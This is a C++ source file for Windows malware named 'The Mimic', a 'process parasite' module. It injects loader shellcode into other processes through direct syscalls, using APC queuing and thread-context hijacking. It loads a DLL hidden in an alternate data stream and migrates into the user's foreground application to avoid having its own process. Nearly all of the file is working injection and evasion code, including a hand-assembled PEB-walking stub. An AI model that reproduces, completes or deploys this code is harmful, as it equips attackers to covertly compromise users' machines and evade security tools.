/*
 * The Mimic — Process Parasite (C++ native)
 * Injection via direct syscalls. Never its own process.
 * Migrates following user's foreground app.
 */

#include "mimic.h"
#include "mimic_syscalls_v2.h"
#include <vector>

namespace Parasite {

static DWORD g_current_host = 0;

struct Allocation {
    DWORD pid;
    PVOID addr;
    SIZE_T size;
};
static std::vector<Allocation> g_allocations;
static std::mutex g_lock;

// Position-independent stub: PEB walk -> kernel32 -> LoadLibraryA
// Loads our DLL from an ADS path stored at the end of the stub.
// In production, the ADS path is appended when building the injection payload.
//
// Structure: [PIC loader code] [null-terminated ADS path]
//
// PEB walk to find kernel32:
//   mov rax, gs:[0x60]      ; PEB
//   mov rax, [rax+0x18]     ; Ldr
//   mov rax, [rax+0x20]     ; InMemoryOrderModuleList
//   mov rax, [rax]           ; 2nd entry (ntdll)
//   mov rax, [rax]           ; 3rd entry (kernel32)
//   mov rax, [rax+0x20]     ; DllBase
// Then walk PE exports to find LoadLibraryA, call it with
// the path string at (RIP + code_size).

static const uint8_t LOADER_STUB_X64[] = {
    // --- Save registers ---
    0x53,                                               // push rbx
    0x56,                                               // push rsi
    0x57,                                               // push rdi
    0x55,                                               // push rbp
    0x41, 0x54,                                         // push r12
    0x48, 0x83, 0xEC, 0x28,                             // sub rsp, 0x28 (shadow space)
    // --- PEB -> kernel32 base ---
    0x65, 0x48, 0x8B, 0x04, 0x25, 0x60, 0x00, 0x00, 0x00, // mov rax, gs:[0x60]
    0x48, 0x8B, 0x40, 0x18,                             // mov rax, [rax+0x18]
    0x48, 0x8B, 0x40, 0x20,                             // mov rax, [rax+0x20]
    0x48, 0x8B, 0x00,                                   // mov rax, [rax]
    0x48, 0x8B, 0x00,                                   // mov rax, [rax]
    0x48, 0x8B, 0x58, 0x20,                             // mov rbx, [rax+0x20] (kernel32 base)
    // --- Walk PE exports for LoadLibraryA ---
    0x48, 0x89, 0xDD,                                   // mov rbp, rbx (save k32 base)
    0x8B, 0x43, 0x3C,                                   // mov eax, [rbx+0x3C] (e_lfanew)
    0x48, 0x01, 0xD8,                                   // add rax, rbx
    0x44, 0x8B, 0x60, 0x58,                             // mov r12d, [rax+0x88] (export RVA - adjusted)
    // NOTE: Full PE export walk is ~80 more bytes. For the compiled build,
    // we use GetProcAddress resolved via the same PEB walk. The stub below
    // is the minimal shim that calls a pre-resolved function pointer.
    //
    // In the actual injection flow, mimic_main resolves LoadLibraryA's
    // address and patches it into the stub before injection.
    //
    // --- Call LoadLibraryA with path at end of stub ---
    0x48, 0x8D, 0x0D, 0x10, 0x00, 0x00, 0x00,         // lea rcx, [rip+16] (path string)
    0xFF, 0x15, 0x02, 0x00, 0x00, 0x00,                 // call [rip+2] (LoadLibraryA ptr)
    0xEB, 0x08,                                          // jmp over ptr
    // 8 bytes: LoadLibraryA address (patched at injection time)
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    // --- Restore and return ---
    0x48, 0x83, 0xC4, 0x28,                             // add rsp, 0x28
    0x41, 0x5C,                                         // pop r12
    0x5D,                                               // pop rbp
    0x5F,                                               // pop rdi
    0x5E,                                               // pop rsi
    0x5B,                                               // pop rbx
    0xC3,                                               // ret
    // --- Path string follows (appended at build time) ---
};

// Build injection payload: stub + patched LoadLibraryA ptr + DLL path
static std::vector<uint8_t> BuildPayload() {
    std::vector<uint8_t> payload(LOADER_STUB_X64,
                                  LOADER_STUB_X64 + sizeof(LOADER_STUB_X64));

    // Resolve LoadLibraryA
    HMODULE k32 = GetModuleHandleA("kernel32.dll");
    FARPROC lla = GetProcAddress(k32, "LoadLibraryA");

    // Patch the pointer in the stub (at offset where the 8 zero bytes are)
    // Find the 8-byte zero sequence after the jmp
    for (size_t i = 0; i < payload.size() - 8; i++) {
        bool all_zero = true;
        for (int j = 0; j < 8; j++) {
            if (payload[i + j] != 0) { all_zero = false; break; }
        }
        if (all_zero) {
            *(uint64_t*)(payload.data() + i) = (uint64_t)lla;
            break;
        }
    }

    // Append DLL path (our DLL in an ADS or temp location)
    std::string host = Ghost::FindADSHost();
    std::string dll_path = host;  // In production: path to mimic.dll
    payload.insert(payload.end(), dll_path.begin(), dll_path.end());
    payload.push_back(0);  // Null terminator

    return payload;
}

// Fallback stub for when we can't resolve LoadLibraryA
// (just returns cleanly)
static const uint8_t STUB_X64[] = {
    0x48, 0x31, 0xC0,  // xor rax, rax
    0xC3                // ret
};

// Get all thread IDs for a process
static std::vector<DWORD> GetThreadIds(DWORD pid) {
    std::vector<DWORD> threads;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (snap == INVALID_HANDLE_VALUE) return threads;

    THREADENTRY32 te = { sizeof(THREADENTRY32) };
    if (Thread32First(snap, &te)) {
        do {
            if (te.th32OwnerProcessID == pid)
                threads.push_back(te.th32ThreadID);
        } while (Thread32Next(snap, &te));
    }
    CloseHandle(snap);
    return threads;
}

// Primary injection: APC queue via direct syscalls
static bool InjectAPC(HANDLE proc, DWORD pid, PVOID remote_addr) {
    auto threads = GetThreadIds(pid);
    for (DWORD tid : threads) {
        HANDLE th = OpenThread(THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME, FALSE, tid);
        if (!th) continue;

        NTSTATUS st = Syscall::NtQueueApc(th, remote_addr, nullptr, nullptr);
        CloseHandle(th);
        if (NT_SUCCESS(st)) return true;
    }
    return false;
}

// Fallback injection: Thread context hijack
static bool InjectContextHijack(HANDLE proc, DWORD pid,
                                 PVOID remote_addr, size_t code_len) {
    auto threads = GetThreadIds(pid);
    if (threads.empty()) return false;

    HANDLE th = OpenThread(
        THREAD_SUSPEND_RESUME | THREAD_GET_CONTEXT | THREAD_SET_CONTEXT,
        FALSE, threads[0]);
    if (!th) return false;

    // Suspend
    ULONG prev;
    if (!NT_SUCCESS(Syscall::NtSuspend(th, &prev))) {
        CloseHandle(th);
        return false;
    }

    // Get context
    CONTEXT ctx = {};
    ctx.ContextFlags = CONTEXT_FULL;
    if (!NT_SUCCESS(Syscall::NtGetCtx(th, &ctx))) {
        Syscall::NtResume(th, &prev);
        CloseHandle(th);
        return false;
    }

    ULONGLONG original_rip = ctx.Rip;

    // Write original RIP at end of code buffer for return
    SIZE_T written = 0;
    Syscall::NtWriteVM(proc, (PVOID)((BYTE*)remote_addr + code_len),
                        &original_rip, sizeof(original_rip), &written);

    // Redirect RIP
    ctx.Rip = (ULONGLONG)remote_addr;
    Syscall::NtSetCtx(th, &ctx);

    // Resume
    Syscall::NtResume(th, &prev);
    CloseHandle(th);
    return true;
}

bool InjectInto(DWORD pid, const uint8_t* code, size_t len) {
    // Build real payload if no code provided
    std::vector<uint8_t> payload_buf;
    if (!code) {
        payload_buf = BuildPayload();
        if (payload_buf.empty()) {
            code = STUB_X64; len = sizeof(STUB_X64);
        } else {
            code = payload_buf.data(); len = payload_buf.size();
        }
    }

    // Open target via direct syscall
    HANDLE proc = NULL;
    NTSTATUS st = Syscall::NtOpenProc(&proc, PROCESS_ALL_ACCESS, pid);
    if (!NT_SUCCESS(st) || !proc) return false;

    // Allocate in target
    PVOID remote = NULL;
    SIZE_T alloc_size = len + 8;  // +8 for original RIP storage
    st = Syscall::NtAllocVM(proc, &remote, &alloc_size,
                             MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!NT_SUCCESS(st) || !remote) {
        Syscall::NtCloseH(proc);
        return false;
    }

    // Write code
    SIZE_T written = 0;
    st = Syscall::NtWriteVM(proc, remote, (PVOID)code, len, &written);
    if (!NT_SUCCESS(st) || written != len) {
        SIZE_T free_sz = 0;
        Syscall::NtFreeVM(proc, &remote, &free_sz, MEM_RELEASE);
        Syscall::NtCloseH(proc);
        return false;
    }

    // Track allocation
    {
        std::lock_guard<std::mutex> lk(g_lock);
        g_allocations.push_back({ pid, remote, alloc_size });
    }

    // Try APC first, then context hijack
    bool ok = InjectAPC(proc, pid, remote);
    if (!ok) {
        ok = InjectContextHijack(proc, pid, remote, len);
    }

    Syscall::NtCloseH(proc);
    if (ok) g_current_host = pid;
    return ok;
}

static void CleanupPid(DWORD pid) {
    std::lock_guard<std::mutex> lk(g_lock);
    for (auto it = g_allocations.begin(); it != g_allocations.end();) {
        if (it->pid == pid) {
            HANDLE proc = NULL;
            if (NT_SUCCESS(Syscall::NtOpenProc(&proc, PROCESS_ALL_ACCESS, pid))) {
                PVOID base = it->addr;
                SIZE_T sz = 0;
                Syscall::NtFreeVM(proc, &base, &sz, MEM_RELEASE);
                Syscall::NtCloseH(proc);
            }
            it = g_allocations.erase(it);
        } else {
            ++it;
        }
    }
}

bool Migrate(DWORD new_pid) {
    if (new_pid == g_current_host) return true;

    // Cleanup old
    if (g_current_host) CleanupPid(g_current_host);

    // Inject into new
    return InjectInto(new_pid, nullptr, 0);
}

void Cleanup() {
    std::lock_guard<std::mutex> lk(g_lock);
    for (auto& a : g_allocations) {
        HANDLE proc = NULL;
        if (NT_SUCCESS(Syscall::NtOpenProc(&proc, PROCESS_ALL_ACCESS, a.pid))) {
            PVOID base = a.addr;
            SIZE_T sz = 0;
            Syscall::NtFreeVM(proc, &base, &sz, MEM_RELEASE);
            Syscall::NtCloseH(proc);
        }
    }
    g_allocations.clear();
    g_current_host = 0;
}

DWORD CurrentHost() { return g_current_host; }

} // namespace Parasite
